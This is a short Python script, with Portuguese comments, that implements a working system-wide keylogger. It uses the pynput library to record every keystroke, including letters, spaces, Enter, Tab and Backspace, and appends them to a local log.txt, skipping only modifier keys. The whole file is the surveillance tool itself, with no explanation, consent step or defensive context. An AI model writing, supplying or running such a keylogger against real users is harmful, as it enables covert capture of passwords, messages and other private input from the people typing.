from pynput import keyboard

IGNORARE_KEYS = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
}

def on_press(key):
    try:
        # Se for uma tecla normal (letra, número, símbolo)
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
            
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("[TAB]")
            elif key == keyboard.Key.backspace:
                f.write("[BACKSPACE]")
            elif key == keyboard.Key.esc:
                f.write("[ESC]")
            elif key in IGNORARE_KEYS:
                pass
            else:
                f.write(f"[{key}]")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()